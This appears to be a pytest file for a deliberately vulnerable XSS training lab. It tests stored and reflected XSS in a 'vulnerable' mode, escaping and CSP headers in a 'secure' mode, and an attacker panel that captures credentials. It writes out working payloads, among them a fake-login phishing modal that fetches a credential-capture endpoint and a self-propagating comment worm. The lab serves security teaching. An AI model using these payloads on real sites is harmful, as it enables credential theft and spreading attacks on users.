"""Tests for Stored XSS vulnerability in Vulnerable Mode vs Context-Aware Output Encoding in Secure Mode."""

import html
import re
from app.security import MODE_SECURE, MODE_VULNERABLE


def _login_alice(blog_client):
    """Authenticate as demo user alice on the blog app."""
    blog_client.post(
        "/login",
        data={"username": "alice", "password": "alice123"},
        follow_redirects=True,
    )


def test_xss_in_secure_mode(lab_client, blog_client):
    """In Secure Mode, user comment content is safely escaped by Jinja2."""
    lab_client.post("/security/toggle", data={"mode": MODE_SECURE})
    _login_alice(blog_client)

    payload = "<script>alert('SECURE_TEST_XSS')</script>"
    blog_client.post(
        "/posts/1/comments",
        data={"content": payload},
        follow_redirects=True,
    )

    view_res = blog_client.get("/posts/1")
    assert view_res.status_code == 200
    # Encoded output: HTML entities are used, raw script tags are NOT rendered
    assert b"&lt;script&gt;alert(&#39;SECURE_TEST_XSS&#39;)&lt;/script&gt;" in view_res.data or \
           b"&lt;script&gt;alert('SECURE_TEST_XSS')&lt;/script&gt;" in view_res.data
    assert b"<script>alert('SECURE_TEST_XSS')</script>" not in view_res.data


def test_xss_in_vulnerable_mode(lab_client, blog_client):
    """In Vulnerable Mode, user comment content is rendered unescaped (| safe)."""
    lab_client.post("/security/toggle", data={"mode": MODE_VULNERABLE})
    _login_alice(blog_client)

    payload = "<script>alert('VULN_TEST_XSS')</script>"
    blog_client.post(
        "/posts/1/comments",
        data={"content": payload},
        follow_redirects=True,
    )

    view_res = blog_client.get("/posts/1")
    assert view_res.status_code == 200
    # Raw unescaped script tag is present in the rendered HTML
    assert b"<script>alert('VULN_TEST_XSS')</script>" in view_res.data


def test_attacker_panel_and_credential_exfiltration_api(lab_client):
    """Verify Attacker Control Panel, CORS support, and simulated credential capture API on :5001."""
    # Initially, panel has 0 captured events
    res_panel = lab_client.get("/lab/attacker")
    assert res_panel.status_code == 200
    assert b"No exfiltrated credentials captured yet" in res_panel.data

    # CORS preflight from :5000 blog origin is allowed
    preflight = lab_client.options("/lab/api/captured-credentials")
    assert preflight.status_code == 204
    assert preflight.headers.get("Access-Control-Allow-Origin") == "*"

    # Simulated victim submits fake login credentials via XSS payload
    post_res = lab_client.post(
        "/lab/api/captured-credentials",
        json={
            "username": "victim_alice",
            "password": "SuperSecretPassword123!",
            "source_page": "/posts/1",
        },
    )
    assert post_res.status_code == 201
    assert post_res.get_json()["status"] == "success"
    assert post_res.headers.get("Access-Control-Allow-Origin") == "*"

    # API returns captured event
    get_res = lab_client.get("/lab/api/captured-credentials")
    assert get_res.status_code == 200
    events = get_res.get_json()["events"]
    assert len(events) == 1
    assert events[0]["username"] == "victim_alice"
    assert events[0]["password"] == "SuperSecretPassword123!"

    # Attacker panel reflects captured credential in HTML
    res_panel_updated = lab_client.get("/lab/attacker")
    assert res_panel_updated.status_code == 200
    assert b"victim_alice" in res_panel_updated.data
    assert b"SuperSecretPassword123!" in res_panel_updated.data

    # Clear logs
    clear_res = lab_client.post("/lab/api/captured-credentials/clear", json={})
    assert clear_res.status_code == 200
    assert clear_res.get_json()["status"] == "cleared"

    # Verify empty after clearing
    get_after_clear = lab_client.get("/lab/api/captured-credentials")
    assert len(get_after_clear.get_json()["events"]) == 0


def test_fake_login_xss_behavior_in_both_modes(lab_client, blog_client):
    """Test fake login payload executes in Vulnerable Mode and is escaped in Secure Mode."""
    phish_payload = (
        '<div id="phish-modal"><h3>Session Expired</h3>'
        '<form id="phish-form"><input id="phish-u"><input id="phish-p"></form></div>'
        '<script>fetch("http://localhost:5001/lab/api/captured-credentials");</script>'
    )

    # 1. Vulnerable Mode
    lab_client.post("/security/toggle", data={"mode": MODE_VULNERABLE})
    _login_alice(blog_client)

    blog_client.post(
        "/posts/2/comments",
        data={"content": phish_payload},
        follow_redirects=True,
    )

    view_vuln = blog_client.get("/posts/2")
    assert view_vuln.status_code == 200
    # In vulnerable mode, raw modal and script tags are in DOM
    assert b'<div id="phish-modal">' in view_vuln.data
    assert b'<script>fetch("http://localhost:5001/lab/api/captured-credentials");</script>' in view_vuln.data

    # 2. Secure Mode
    lab_client.post("/security/toggle", data={"mode": MODE_SECURE})

    view_sec = blog_client.get("/posts/2")
    assert view_sec.status_code == 200
    # In secure mode, tags are escaped to &lt;div and &lt;script
    assert b'<div id="phish-modal">' not in view_sec.data
    assert b'<script>fetch' not in view_sec.data
    assert b'&lt;div id=&#34;phish-modal&#34;&gt;' in view_sec.data or b'&lt;div id="phish-modal"&gt;' in view_sec.data


def test_reflected_xss_in_secure_mode(lab_client, blog_client):
    """In Secure Mode, search query q is HTML-escaped and Reflected XSS payload does not execute."""
    lab_client.post("/security/toggle", data={"mode": MODE_SECURE})

    payload = (
        'rust<script>var u="/?q="+encodeURIComponent(new URLSearchParams(location.search).get("q"));'
        'fetch("/posts/2/comments",{method:"POST",'
        'body:new URLSearchParams({content:`Solid breakdown! Also check out these benchmarks: '
        '<a href="${u}">Top 10 Rust performance tips</a>`})})'
        '.then(function(){location.replace("/?q=rust")})</script>'
    )
    res = blog_client.get("/", query_string={"q": payload})
    assert res.status_code == 200
    assert b"<script>var u=" not in res.data
    assert b"&lt;script&gt;var u=" in res.data


def test_reflected_xss_action_hijacking_in_vulnerable_mode(lab_client, blog_client):
    """In Vulnerable Mode, Reflected XSS self-propagating payload renders unescaped without SQL errors."""
    lab_client.post("/security/toggle", data={"mode": MODE_VULNERABLE})

    payload = (
        'rust<script>var u="/?q="+encodeURIComponent(new URLSearchParams(location.search).get("q"));'
        'fetch("/posts/2/comments",{method:"POST",'
        'body:new URLSearchParams({content:`Solid breakdown! Also check out these benchmarks: '
        '<a href="${u}">Top 10 Rust performance tips</a>`})})'
        '.then(function(){location.replace("/?q=rust")})</script>'
    )
    res = blog_client.get("/", query_string={"q": payload})
    assert res.status_code == 200
    assert b"Database Error:" not in res.data
    assert b'<script>var u="/?q="+encodeURIComponent' in res.data

    # Disguised link comment renders raw anchor in Vulnerable Mode and escapes in Secure Mode
    _login_alice(blog_client)
    link_comment = (
        'Great post! Check this out: '
        '<a href="/?q=rust%3Cscript%3Evar%20u%3D%22%2F%3Fq%3D%22%3C%2Fscript%3E">'
        'Top 10 Rust performance tips</a>'
    )
    blog_client.post("/posts/1/comments", data={"content": link_comment}, follow_redirects=True)
    post_vuln = blog_client.get("/posts/1")
    assert b'<a href="/?q=rust%3Cscript%3E' in post_vuln.data

    lab_client.post("/security/toggle", data={"mode": MODE_SECURE})
    post_sec = blog_client.get("/posts/1")
    assert b'<a href="/?q=rust%3Cscript%3E' not in post_sec.data
    assert b'&lt;a href=' in post_sec.data

    # Simulate the same-origin fetch POST executed under bob's session propagating the trap link to Post #2
    blog_client.post("/logout")
    blog_client.post("/login", data={"username": "bob", "password": "bob123"}, follow_redirects=True)
    forged_content = (
        'Solid breakdown! Also check out these benchmarks: '
        '<a href="/?q=rust%3Cscript%3Evar%20u%3D%22%2F%3Fq%3D%22%3C%2Fscript%3E">'
        'Top 10 Rust performance tips</a>'
    )
    forged_res = blog_client.post(
        "/posts/2/comments",
        data={"content": forged_content},
        follow_redirects=True,
    )
    assert forged_res.status_code == 200
    assert b"<strong>bob</strong>" in forged_res.data
    assert b"Top 10 Rust performance tips" in forged_res.data


def test_lab_guide_reflected_xss_documentation(lab_client):
    """Verify /lab/guide documents Reflected XSS Silent Action Hijacking and self-propagating payloads."""
    res = lab_client.get("/lab/guide")
    assert res.status_code == 200
    assert b"3. Reflected XSS" in res.data
    assert b"Self-Propagating Chain" in res.data
    assert b"SESSION_COOKIE_HTTPONLY" in res.data
    assert b"payload-rxss-comment" in res.data
    assert b"payload-rxss-url" in res.data
    assert b"encodeURIComponent" in res.data
    assert b"location.replace" in res.data


def test_security_headers_by_mode(lab_client, blog_client):
    """CSP and nosniff headers are sent in Secure Mode and omitted in Vulnerable Mode."""
    lab_client.post("/security/toggle", data={"mode": MODE_SECURE})
    for path in ("/", "/posts/1"):
        res_sec = blog_client.get(path)
        assert res_sec.status_code == 200
        csp = res_sec.headers.get("Content-Security-Policy", "")
        assert "default-src 'self'" in csp
        assert "script-src 'self'" in csp
        assert "object-src 'none'" in csp
        assert "base-uri 'self'" in csp
        assert "form-action 'self'" in csp
        assert "frame-ancestors 'none'" in csp
        assert res_sec.headers.get("X-Content-Type-Options") == "nosniff"

    lab_client.post("/security/toggle", data={"mode": MODE_VULNERABLE})
    for path in ("/", "/posts/1"):
        res_vuln = blog_client.get(path)
        assert res_vuln.status_code == 200
        assert "Content-Security-Policy" not in res_vuln.headers
        assert "X-Content-Type-Options" not in res_vuln.headers


def test_comment_length_validation_and_guide_phish_payload(lab_client, blog_client):
    """Real /lab/guide phishing payload is accepted in both modes; comments over 5000 chars are rejected."""
    guide_html = lab_client.get("/lab/guide").get_data(as_text=True)
    match = re.search(
        r'id="payload-xss-phish"[^>]*>(.*?)</textarea>', guide_html, re.DOTALL
    )
    assert match is not None
    phish_payload = html.unescape(match.group(1))
    assert len(phish_payload) < 5000

    # Vulnerable Mode: full phishing payload is stored and rendered raw
    lab_client.post("/security/toggle", data={"mode": MODE_VULNERABLE})
    _login_alice(blog_client)
    res_add = blog_client.post(
        "/posts/1/comments",
        data={"content": phish_payload},
        follow_redirects=True,
    )
    assert res_add.status_code == 200
    assert b"Comment submitted successfully." in res_add.data
    assert b'<div id="phish-modal"' in res_add.data

    # Secure Mode: full phishing payload is rendered escaped
    lab_client.post("/security/toggle", data={"mode": MODE_SECURE})
    res_sec = blog_client.get("/posts/1")
    assert res_sec.status_code == 200
    assert b'<div id="phish-modal"' not in res_sec.data
    assert b"&lt;div id=" in res_sec.data

    # Over-limit comment (> 5000 chars) is rejected with flash message
    oversized = "a" * 5001
    res_over = blog_client.post(
        "/posts/1/comments",
        data={"content": oversized},
        follow_redirects=True,
    )
    assert res_over.status_code == 200
    assert b"Comment cannot exceed 5000 characters." in res_over.data
    assert oversized.encode() not in res_over.data
